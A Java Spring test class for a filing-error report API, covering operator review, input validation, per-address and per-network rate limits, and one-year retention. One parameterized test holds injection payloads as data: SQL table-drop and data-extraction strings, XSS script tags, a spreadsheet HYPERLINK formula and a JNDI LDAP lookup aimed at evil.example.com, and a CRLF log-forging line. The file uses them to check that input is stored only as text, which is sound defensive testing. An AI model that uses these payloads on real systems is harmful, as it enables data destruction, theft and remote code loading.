package tieout.report;

import static org.assertj.core.api.Assertions.assertThat;
import static org.springframework.security.test.web.servlet.request.SecurityMockMvcRequestPostProcessors.csrf;

import java.util.List;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.http.MediaType;
import org.springframework.jdbc.core.simple.JdbcClient;
import org.springframework.test.web.servlet.assertj.MockMvcTester;
import org.springframework.test.web.servlet.assertj.MvcTestResult;
import tieout.ApiTest;
import tieout.admin.AdminBrowser;
import tools.jackson.databind.json.JsonMapper;

@ApiTest
class ReportTest {

    private static final String FILING = "20260318000001";

    @Autowired
    private MockMvcTester mvc;

    @Autowired
    private JdbcClient jdbc;

    @Autowired
    private Reports reports;

    @BeforeEach
    void filing() {
        jdbc.sql("INSERT INTO filing VALUES (:no, '가상전자', '사업보고서 (2025.12)')").param("no", FILING).update();
    }

    @Test
    void aReportReachesTheOperatorUntilItIsDone() {
        assertThat(send("10.0.1.1", """
                {"rceptNo": "%s", "rule": "cal-sum", "verdict": "오류", "item": "자산총계", "note": "<b>맞는</b> 금액"}
                """.formatted(FILING))).hasStatus(204);
        AdminBrowser operator = AdminBrowser.entered(mvc, jdbc);
        assertThat(operator.get("/reports")).bodyJson().isLenientlyEqualTo("""
                {"total": 1, "items": [{"rceptNo": "%s", "company": "가상전자", "rule": "cal-sum", "verdict": "오류",
                                        "item": "자산총계", "note": "<b>맞는</b> 금액", "done": false}]}
                """.formatted(FILING));
        long id = jdbc.sql("SELECT id FROM report").query(Long.class).single();
        assertThat(operator.post("/reports/" + id + "/done", "{\"done\": true}")).hasStatus(204);
        assertThat(operator.get("/reports")).bodyJson().extractingPath("$.total").isEqualTo(0);
        assertThat(operator.get("/reports?done=true")).bodyJson().extractingPath("$.total").isEqualTo(1);
        assertThat(operator.post("/reports/" + id + "/done", "{\"done\": false}")).hasStatus(204);
        assertThat(operator.get("/reports")).bodyJson().extractingPath("$.total").isEqualTo(1);
        assertThat(operator.post("/reports/0/done", "{\"done\": true}")).hasStatus(404);
        assertThat(mvc.get().uri("/api/admin/reports")).hasStatus(404);
    }

    @Test
    void anUnpublishedFileLeavesNoContent() {
        assertThat(send("10.0.1.2", """
                {"rule": "cal-sum", "verdict": "오류", "item": "비공개 과목 1,234", "note": "이상합니다"}
                """)).hasStatus(204);
        assertThat(jdbc.sql("SELECT (at AT TIME ZONE 'Asia/Seoul')::time = '00:00' FROM report")
                .query(Boolean.class).single()).isTrue();
        assertThat(jdbc.sql("SELECT count(*) FROM report WHERE item IS NULL AND rcept_no IS NULL AND rule = 'cal-sum'")
                .query(Integer.class).single()).isEqualTo(1);
    }

    @Test
    void whatIsNotAReportIsRefused() {
        List<String> bodies = List.of(
                "{\"note\": \" \"}",
                "{\"note\": \"가\", \"rceptNo\": \"20260318000002\"}",
                "{\"note\": \"가\", \"rceptNo\": \"1\"}",
                "{\"note\": \"가\", \"rule\": \"비공개 회사\"}",
                "{\"note\": \"가\", \"verdict\": \"비공개 회사\"}",
                "{\"note\": \"" + "가".repeat(1001) + "\"}");
        for (String body : bodies) {
            assertThat(send("10.0.1.3", body)).as(body).hasStatus(400);
        }
        assertThat(jdbc.sql("SELECT count(*) FROM report").query(Integer.class).single()).isZero();
    }

    @ParameterizedTest
    @ValueSource(strings = {
        "'); DROP TABLE report; --",
        "' || (SELECT string_agg(id::text, ',') FROM account) || '",
        "<script>alert(1)</script><img src=x onerror=alert(1)>",
        "=HYPERLINK(\"https://evil.example.com\",\"열기\")",
        "한 줄\r\n2026-12-30 ERROR 지어낸 로그",
        "${jndi:ldap://evil.example.com/a} :note ? %s",
    })
    void whateverIsWrittenIsOnlyText(String text) {
        String quoted = new JsonMapper().writeValueAsString(text);
        assertThat(send("10.0.1." + Math.floorMod(text.hashCode(), 200), """
                {"rceptNo": "%s", "item": %s, "note": %s}""".formatted(FILING, quoted, quoted))).hasStatus(204);
        assertThat(jdbc.sql("SELECT note FROM report").query(String.class).single()).isEqualTo(text);
        assertThat(jdbc.sql("SELECT item FROM report").query(String.class).single()).isEqualTo(text);
    }

    @Test
    void aNullCharacterIsRefusedBeforeTheDatabase() {
        assertThat(send("10.0.2.1", "{\"note\": \"가\\u0000나\"}")).hasStatus(400);
    }

    @Test
    void oneAddressCannotFloodTheList() {
        for (int count = 0; count < ReportController.A_MINUTE; count++) {
            assertThat(send("10.0.1.4", "{\"note\": \"가\"}")).hasStatus(204);
        }
        assertThat(send("10.0.1.4", "{\"note\": \"가\"}")).hasStatus(429);
        jdbc.sql("INSERT INTO report (note) SELECT '가' FROM generate_series(1, :many)")
                .param("many", Reports.A_DAY).update();
        assertThat(send("10.0.1.5", "{\"note\": \"가\"}")).hasStatus(429);
    }

    @Test
    void oneNetworkHasItsOwnDailyShare() {
        for (int count = 0; count < 4; count++) {
            assertThat(send("2001:db8:1:2::" + count, "{\"note\": \"가\"}")).hasStatus(204);
        }
        assertThat(send("2001:db8:1:2:ffff::1", "{\"note\": \"가\"}")).hasStatus(204);
        assertThat(send("2001:db8:1:2:ffff::2", "{\"note\": \"가\"}")).hasStatus(429);
        assertThat(send("2001:db8:1:3::1", "{\"note\": \"가\"}")).hasStatus(204);
    }

    @Test
    void reportsAreKeptForAYear() {
        jdbc.sql("""
                INSERT INTO report (at, note) VALUES (now() - interval '1 year 1 day', '옛것'),
                    (now() - interval '11 months', '새것')
                """).update();
        reports.forgetOld();
        assertThat(jdbc.sql("SELECT note FROM report").query(String.class).list()).containsExactly("새것");
    }

    private MvcTestResult send(String address, String body) {
        return mvc.post().uri("/api/reports").with(csrf()).remoteAddress(address)
                .contentType(MediaType.APPLICATION_JSON).content(body).exchange();
    }
}
